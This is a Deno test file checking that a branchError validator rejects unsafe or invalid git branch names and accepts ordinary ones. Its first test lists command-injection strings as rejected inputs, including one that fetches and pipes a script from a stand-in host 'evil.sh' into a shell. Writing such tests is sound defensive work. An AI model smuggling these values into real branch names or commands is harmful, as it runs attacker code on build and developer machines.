import assert from "node:assert/strict";

import { branchError } from "./run.ts";

Deno.test("branch names a shell would read are not passed on", async () => {
  for (
    const branch of [
      "feat$(touch${IFS}x)",
      "fix$(curl${IFS}-s${IFS}evil.sh|sh)",
      "a`id`",
      'quote"d',
      "semi;colon",
      "-starts-with-a-dash",
      "",
      "HEAD",
    ]
  ) {
    const error = await branchError(branch);
    assert.equal(typeof error, "string", branch);
  }
});

Deno.test("branch names git refuses are not passed on", async () => {
  for (const branch of ["a..b", "a/", "a//b", "a.lock", "a/.b"]) {
    assert.match(
      (await branchError(branch)) ?? "",
      /not a valid git branch name/,
      branch,
    );
  }
});

Deno.test("ordinary branch names are passed on", async () => {
  for (
    const branch of ["main", "audit/fx-C7", "v1.2.3", "feat/a+b_c-d.e"]
  ) {
    assert.equal(await branchError(branch), undefined, branch);
  }
});
